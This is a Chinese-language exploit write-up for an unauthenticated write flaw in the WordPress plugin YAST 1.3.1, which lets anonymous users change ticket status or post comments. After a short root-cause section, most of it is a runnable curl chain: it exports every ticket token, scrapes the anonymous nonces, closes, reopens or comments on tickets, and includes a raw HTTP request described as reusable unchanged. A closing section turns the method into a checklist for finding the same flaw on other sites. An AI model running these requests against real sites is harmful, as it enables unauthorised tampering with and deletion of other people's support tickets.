# YAST 1.3.1 admin-post yastupdate 未认证写

## 一、根因（源码定位）

`yast/hooks.php`：

```php
add_action('admin_post_nopriv_yastupdate', array($this, 'update'));
add_action('admin_post_yastupdate',        array($this, 'update'));
```

`admin_post_nopriv_*` 意味着**未登录（uid=0）也能直接打到 `update()`**。`update()` 的校验只有两层：

1. `can_edit()`：把提交/GET 里的 `token` 与工单 meta 里的 ticket token 比对；
2. `wp_verify_nonce($_POST['ticket_status'], 'ticket_status')` 或 `wp_verify_nonce($_POST['ticket_comment'], 'ticket_comment')`。

问题在于 nonce 本身不是秘密：工单详情页模板对**匿名访客**也输出

```html
<input type="hidden" id="ticket_status"  name="ticket_status"  value="<nonce>" />
<input type="hidden" id="ticket_comment" name="ticket_comment" value="<nonce>" />
<form action="https://<TARGET>/wp-admin/admin-post.php?token=<ticket token>" method="post" id="yast_comment">
```

而 ticket token 又可由 `admin-ajax.php` 的 `action=yastsearch` **匿名批量导出**。于是「token + nonce」这套唯一防线被匿名者自己拿全 → 任意公开工单可写。

`post_status` 白名单：`open` / `closed` / `trash`。`trash` 即删除性影响。

## 二、完整复现链（零 Cookie、零账号）

```bash
TARGET=https://<TARGET>

# 1. 匿名导出全部工单的 ID + token
curl -s "$TARGET/wp-admin/admin-ajax.php" -F 'action=yastsearch' -o search.json
# 回显形如 [{"ID":3085,"post_title":"...","token":"<hex40>",...}, ...]

# 2. 取目标工单页上的匿名 nonce
curl -s "$TARGET/?post_type=yast&p=3085&token=<TOKEN>" -o t.html
grep -oE 'name="ticket_(status|comment)" value="[a-f0-9]+"' t.html
# ticket_status=<N1>  ticket_comment=<N2>

# 3. 未认证改状态 -> closed
curl -s -i "$TARGET/wp-admin/admin-post.php?token=<TOKEN>" \
  -F 'action=yastupdate' \
  -F 'ticket=3085' \
  -F 'post_status=closed' \
  -F 'ticket_status=<N1>' \
  -F '_wp_http_referer=/'
# HTTP/2 302
# Location: $TARGET/?post_type=yast&p=3085&token=<TOKEN>&confirm_reply=1&_wp_http_referer=%2F&alert=closed#yast_comment_link

# 4. 回读确认
curl -s "$TARGET/wp-admin/admin-ajax.php" -F 'action=yastsearch' | grep -o '"ID":3085[^}]*'
# 期望 post_status:"closed"

# 5. 还原（验证纪律：只做往返，不用 trash）
curl -s -i "$TARGET/wp-admin/admin-post.php?token=<TOKEN>" \
  -F 'action=yastupdate' -F 'ticket=3085' -F 'post_status=open' \
  -F 'ticket_status=<N1>' -F '_wp_http_referer=/'
# 302 ...&alert=open ; 回读 post_status:"open"

# 6. 追加评论（另一种破坏面：向工单作者/管理员发信 + 页面注入内容）
curl -s -i "$TARGET/wp-admin/admin-post.php?token=<TOKEN>" \
  -F 'action=yastupdate' -F 'ticket=3085' \
  -F 'comment=<text>' -F 'ticket_comment=<N2>'
```

## 三、原始请求包（可原样改用）

```http
POST /wp-admin/admin-post.php?token=<TOKEN> HTTP/1.1
Host: <TARGET>
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="action"

yastupdate
--X
Content-Disposition: form-data; name="ticket"

3085
--X
Content-Disposition: form-data; name="post_status"

closed
--X
Content-Disposition: form-data; name="ticket_status"

<N1>
--X
Content-Disposition: form-data; name="_wp_http_referer"

/
--X--
```

## 四、判据

| 阶段 | 判据 |
|---|---|
| 指纹 | `action=yastsearch` 返回 JSON 数组，元素含 `ID` / `post_title` / `token` |
| nonce 可得 | 工单页 HTML 含 `ticket_status` 与 `ticket_comment` 两个 hidden input，且 form action 指向 `admin-post.php?token=` |
| 写成立 | `admin-post.php` 返回 **302** 且 Location 带 `alert=closed`（或 `alert=open`/`alert=trash`） |
| 落库 | 再跑 `yastsearch`，该 ID 的 `post_status` 变为提交值 |
| 失败 | 302 带 `alert=error`/200 空 → nonce 过期或 token 与 ticket 不匹配；403/404 → WAF 或插件路径不存在 |

## 五、影响面与边界

- 未认证（匿名）→ 任意**公开**工单：改状态（open/closed/trash）、追加评论（触发通知邮件）。
- 私有/未公开工单在 `yastsearch` 中不出现，拿不到 token，写不进去。
- 属完整性/可用性问题，非 RCE、非读库。

## 六、同类站点复用要点

1. 先找 `admin_post_nopriv_` 前缀的注册（grep 插件目录 `add_action('admin_post_nopriv_`）。
2. 再看 `wp_verify_nonce` 的 nonce 是否被前台模板对匿名输出（搜 `wp_create_nonce` 与 hidden input）。
3. 再看对象标识（token/id）是否被任何未认证 ajax 批量返回。
   三者同时成立即「伪 nonce 防护」，等价于无鉴权写。